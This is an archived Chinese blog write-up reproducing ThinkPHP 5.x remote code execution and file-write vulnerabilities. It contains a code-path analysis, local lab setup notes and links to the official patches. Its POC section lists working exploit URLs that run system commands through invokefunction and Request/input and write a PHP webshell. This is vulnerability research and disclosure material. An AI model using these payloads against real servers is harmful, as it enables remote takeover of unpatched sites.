---
title: ThinkPHP5多个RCE+文件写入漏洞
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/692b.html
published_at: '2018-12-12'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- PHP
- VulRepro
summary: ThinkPHP漏洞 跟着大佬学习下
license: 版权归原作者所有
content_hash: sha256:3b268b5e7cc398f00bc7ac0f517e23f0bca3dd4b87fc58c48064c97f9c8cdc30
---

> **原文标题**：ThinkPHP5多个RCE+文件写入漏洞
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/692b.html>
> **发布日期**：2018-12-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

ThinkPHP漏洞 跟着大佬学习下

# 摘要

近日thinkphp团队发布了版本更新<https://blog.thinkphp.cn/869075> ，其中修复了一处getshell漏洞。

# 影响范围

5.x < 5.1.31
<= 5.0.23

# 危害

远程代码执行

# 漏洞分析

**以下漏洞分析源于斗鱼SRC公众号:斗鱼安全应急响应中心**
分析补丁：`802f284bec821a608e7543d91126abc5901b2815`
路由信息中`controller`的部分进行了过滤，可知问题出现在路由调度时。

![](./images/01.webp)

以5.1.23版本进行分析，执行路由调度的代码如下：

![](./images/02.webp)

其中使用了`$this->app->controller`方法来实例化控制器，然后调用实例中的方法。跟进`controller`方法：

![](./images/03.webp)

其中通过parseModuleAndClass方法解析出`$module`和`$class`，然后实例化`$class`。
`rseModuleAndClass`方法中，当`$name`以反斜线\开始时直接将其作为类名。利用命名空间的特点，如果可以控制此处的`$name`（即路由中的controller部分），那么就可以实例化任何一个类。
接着，我们再往回看路由解析的代码。其中`route/dispatch/Url.php:: parseUrl`方法调用了`route/Rule.php:: parseUrlPath`来解析`pathinfo`中的路由信息

![](./images/04.webp)

代码比较简单，就是使用/对`$url`进行分割，未进行任何过滤。
其中的路由url从`Request::path()`中获取

![](./images/05.webp)

由于`var_pathinfo`的默认配置为`s`，我们可利用`$_GET['s']`来传递路由信息，也可利用`pathinfo`来传递，但测试时`windows`环境下会将`$_SERVER['pathinfo']`中的`\`替换为`/`。
结合前面分析可得初步利用代码如下：`index.php?s=index/\namespace\class/method` ，这将会实例化`\namespace\class`类并执行`method`方法。
然而利用过程中会存在一些限制，部分类在实例化时由于缺少参数而报错。
经过一番寻找，在`\think\Request`类中找到可以利用的方法`input`。以下为执行`phpinfo`

![](./images/06.webp)

# 环境搭建

## TP5.0.*

直接从官网下载完整包解压到www（网站根目录）目录即可，URL指向public目录（如：<http://localhost/TP5.0.22/public/> ）

## TP5.1.*

官方不再提供完整版下载，笔者从`composer`下载最新版后与官方GitHub进行了对比，发现以下几个仓库
[Framework](https://github.com/top-think/framework)
[think](https://github.com/top-think/think)
[think-installer](https://github.com/top-think/think-installer)
发现`framework`仓库就是完整版中的`thinkphp`目录

![](./images/07.webp)

![](./images/08.webp)

`think`仓库是`thinkphp`的主架构
`think-installer`对应路径为`path\to\thinkphp\vendor\topthink\think-installer`
那么整合下就好了
最终目录架构

![](./images/09.webp)

访问下

![](./images/10.webp)

# POC

## TP版本5.0.21：

`http://localhost/thinkphp_5.0.21/?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id`

![](./images/11.webp)

`http://localhost/thinkphp_5.0.21/?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1`

![](./images/12.webp)

## TP版本5.0.22：

`http://url/to/thinkphp_5.0.22/?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id`

![](./images/13.webp)

`http://url/to/thinkphp_5.0.22/?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1`

![](./images/14.webp)

## TP5.1.*

**thinkphp5.1.29为例**

**1、代码执行:**
`http://url/to/thinkphp5.1.29/?s=index/\think\Request/input&filter=phpinfo&data=1`

![](./images/15.webp)

**2、命令执行:**
`http://url/to/thinkphp5.1.29/?s=index/\think\Request/input&filter=system&data=操作系统命令`

![](./images/16.webp)

**3、文件写入（写shell）：**
`http://url/to/thinkphp5.1.29/?s=index/\think\template\driver\file/write&cacheFile=shell.php&content=%3C?php%20phpinfo();?%3E`

![](./images/17.webp)

**4、未知:**
`http://url/to/thinkphp5.1.29/?s=index/\think\view\driver\Php/display&content=%3C?php%20phpinfo();?%3E`

**5、代码执行:**
`http://url/to/thinkphp5.1.29/?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1`

![](./images/18.webp)

**6、命令执行:**
`http://url/to/thinkphp5.1.29/?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=操作系统命令`

![](./images/19.webp)

**7、代码执行:**
`http://url/to/thinkphp5.1.29/?s=index/\think\Container/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1`

![](./images/20.webp)

**8、命令执行:**
`http://url/to/thinkphp5.1.29/?s=index/\think\Container/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=操作系统命令`

![](./images/21.webp)

# 修复方案

## 官方现已推出补丁 建议开发者进行修复

Thinkphp v5.0.x补丁地址: <https://github.com/top-think/framework/commit/b797d72352e6b4eb0e11b6bc2a2ef25907b7756f>

Thinkphp v5.1.x补丁地址: <https://github.com/top-think/framework/commit/802f284bec821a608e7543d91126abc5901b2815>
